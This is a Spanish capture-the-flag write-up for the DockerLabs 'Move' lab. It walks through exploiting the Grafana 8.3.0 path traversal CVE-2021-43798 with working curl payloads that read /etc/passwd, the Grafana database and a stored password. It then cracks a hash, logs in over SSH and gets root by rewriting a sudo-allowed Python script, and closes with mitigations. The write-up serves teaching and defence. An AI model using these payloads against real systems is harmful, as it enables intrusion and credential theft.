# Move
Laboratorio para practicar la explotación de un Directory Traversal para obtener acceso SSH y escalada de privilegios con GTFOBins.
# Move — DockerLabs | Writeup

> Máquina vulnerable de [DockerLabs](https://dockerlabs.es).
> **Resumen de la intrusión:** LFI en Grafana 8.3.0 (CVE-2021-43798) → lectura de un fichero con credenciales → acceso SSH como `freddy` → abuso de `sudo` sobre un script Python editable → **root**.

| | |
|---|---|
| **Plataforma** | DockerLabs |
| **IP** | `172.17.0.2` |
| **Técnicas** | LFI / Directory Traversal, cracking de hash PBKDF2, reutilización de credenciales, abuso de `sudo` |
| **CVE** | CVE-2021-43798 (Grafana) |

---

## 1. Enumeración

### Escaneo de puertos

```bash
nmap -sCV -p- --open -n -Pn 172.17.0.2
```

![nmap](images/01-nmap.png)

| Puerto | Servicio | Versión |
|---|---|---|
| 21/tcp | FTP | vsftpd 3.0.3 (login anónimo permitido, dir `mantenimiento` escribible) |
| 22/tcp | SSH | OpenSSH 9.6p1 (Debian) |
| 80/tcp | HTTP | Apache 2.4.58 (página por defecto de Debian) |
| 3000/tcp | HTTP | **Grafana** (redirige a `/login`) |

El puerto 80 solo muestra la página por defecto de Apache y el FTP anónimo no aporta nada decisivo. El servicio interesante es **Grafana en el 3000**.

---

## 2. Reconocimiento del servicio — versión de Grafana

Abriendo `http://172.17.0.2:3000/login`, en la parte inferior de la pantalla de login Grafana muestra su **versión: `v8.3.0`**.

![Grafana login](images/02-grafana-login.png)

> **Metodología:** identificar servicio → anotar la **versión exacta** → buscar *"\<servicio\> \<versión\> exploit / CVE"*.

Buscando *"Grafana 8.3.0 exploit"* se llega a **Exploit-DB (EDB-ID 50581)** → **CVE-2021-43798**, un *Directory Traversal / Arbitrary File Read* que afecta a Grafana `v8.0.0-beta1` hasta `v8.3.0`.

![Exploit-DB CVE-2021-43798](images/03-exploitdb-cve.png)

La causa: los endpoints de los *plugins* (`/public/plugins/<plugin>/`) sirven ficheros estáticos **sin sanear el `../`**, permitiendo recorrer el sistema de ficheros.

---

## 3. Explotación — Lectura arbitraria de ficheros

El vector pide un fichero saliendo del directorio del plugin con `../`. La clave es **`--path-as-is`**, para que `curl` **no colapse** los `../` antes de enviarlos.

```bash
curl --path-as-is http://172.17.0.2:3000/public/plugins/alertlist/../../../../../../../../etc/passwd
```

![LFI /etc/passwd](images/04-lfi-passwd.png)

```
root:x:0:0:root:/root:/bin/bash
...
grafana:x:103:105::/usr/share/grafana:/bin/false
freddy:x:1000:1000::/home/freddy:/bin/bash
```

Confirmada la LFI. Existe un usuario con shell: **`freddy`**. También se puede usar el exploit público de Exploit-DB, que ofrece un modo interactivo `Read file >`:

![exploit.py](images/05-exploit-py.png)

---

## 4. Post-explotación — Buscar credenciales

### 4.1 `grafana.ini` y `grafana.db` (callejón sin salida)

El camino "de libro" es ir a por la config y la base de datos de Grafana:

```bash
# Configuración
curl --path-as-is http://172.17.0.2:3000/public/plugins/alertlist/../../../../../../../../etc/grafana/grafana.ini

# Base de datos SQLite (binaria -> -o)
curl --path-as-is -o grafana.db \
  http://172.17.0.2:3000/public/plugins/alertlist/../../../../../../../../var/lib/grafana/grafana.db
```

El `grafana.ini` está con todos los valores por defecto (comentados con `;`). En la base de datos sacamos el hash del admin:

```bash
sqlite3 grafana.db "SELECT login,password,salt FROM user;"
# admin | 9991113c...95ca | 1Qj95ctU7l
```

Grafana guarda la contraseña como **PBKDF2-HMAC-SHA256, 10000 iteraciones**. Se convierte al formato de hashcat (modo 10900 → `sha256:iter:saltB64:hashB64`):

```bash
SALT=$(echo -n '1Qj95ctU7l' | base64)
HASH=$(echo -n '9991113c4f1f82c84dd11fb4c7578cb6a1cbae1a2dd18e8d25c99937bce23cf620c474f14007cd8cdba6dac6976763a195ca' | xxd -r -p | base64)
echo "sha256:10000:${SALT}:${HASH}" > grafana.hash

hashcat -m 10900 grafana.hash /usr/share/wordlists/rockyou.txt
# -> admin
```

La contraseña del admin de Grafana es **`admin`** (el valor por defecto). **No se reutiliza** en SSH para `freddy`, así que esta vía no lleva a ningún sitio. El panel, además, está vacío (sin dashboards ni data sources). Útil como ejercicio de cracking, pero es un **callejón sin salida** en esta máquina.

### 4.2 La credencial real — `/tmp/pass.txt`

Probando rutas comunes con la misma LFI, aparece una contraseña dejada en `/tmp`:

```bash
curl --path-as-is http://172.17.0.2:3000/public/plugins/alertlist/../../../../../../../../tmp/pass.txt
# t9sH76gpQ82UFeZ3GXZS
```

---

## 5. Acceso — SSH como `freddy`

```bash
ssh freddy@172.17.0.2
# password: t9sH76gpQ82UFeZ3GXZS
```

```
freddy@e097b7369369:~$ id
uid=1000(freddy) gid=1000(freddy) groups=1000(freddy)
```

---

## 6. Escalada de privilegios → root

### Enumeración de `sudo`

```bash
sudo -l
```
```
User freddy may run the following commands on e097b7369369:
    (ALL) NOPASSWD: /usr/bin/python3 /opt/maintenance.py
```

`freddy` puede ejecutar como **root, sin contraseña**, un script Python concreto. Revisamos permisos y contenido:

```bash
ls -la /opt/maintenance.py
# -rw-r--r-- 1 freddy freddy 35 ... /opt/maintenance.py   <- lo posee freddy (escribible)
ls -ld /opt
# drwxrwxrwx 1 root root ... /opt                          <- directorio 777

cat /opt/maintenance.py
# print("Server under beta testing")
```

El script no hace nada peligroso **por defecto**, pero `freddy` es el **dueño del fichero** (y `/opt` es `777`), así que puede **reescribirlo**. Metemos una shell y lo lanzamos con `sudo`:

```bash
echo -e 'import os\nos.system("/bin/bash")' > /opt/maintenance.py
sudo /usr/bin/python3 /opt/maintenance.py
```

```
root@e097b7369369:/home/freddy# whoami
root
```

**Root conseguido.** 🏁

---

## 7. Resumen de la cadena

```
nmap
  └── Grafana 8.3.0 (puerto 3000)
        └── CVE-2021-43798 (LFI / Directory Traversal)
              ├── /etc/passwd            -> usuario freddy
              ├── grafana.db -> hash admin -> "admin"  (callejón sin salida)
              └── /tmp/pass.txt          -> contraseña de freddy
                    └── SSH como freddy
                          └── sudo -l: python3 /opt/maintenance.py (NOPASSWD)
                                └── /opt/maintenance.py editable -> os.system("/bin/bash")
                                      └── ROOT
```

---

## 8. Mitigaciones

- **Grafana:** actualizar a **≥ 8.3.1** (corrige CVE-2021-43798). Cambiar `admin_password` y `secret_key` por defecto. No exponer el puerto 3000 a toda la red.
- **Credenciales:** no dejar contraseñas en claro en el sistema de ficheros (`/tmp/pass.txt`).
- **`sudo`:** no dar `NOPASSWD` sobre scripts que el usuario pueda modificar. El script y su directorio deben pertenecer a `root` y **no** ser escribibles por el usuario (`/opt` nunca debería ser `777`).

---

*Writeup con fines educativos. Explotación realizada en un entorno de laboratorio controlado (DockerLabs).*
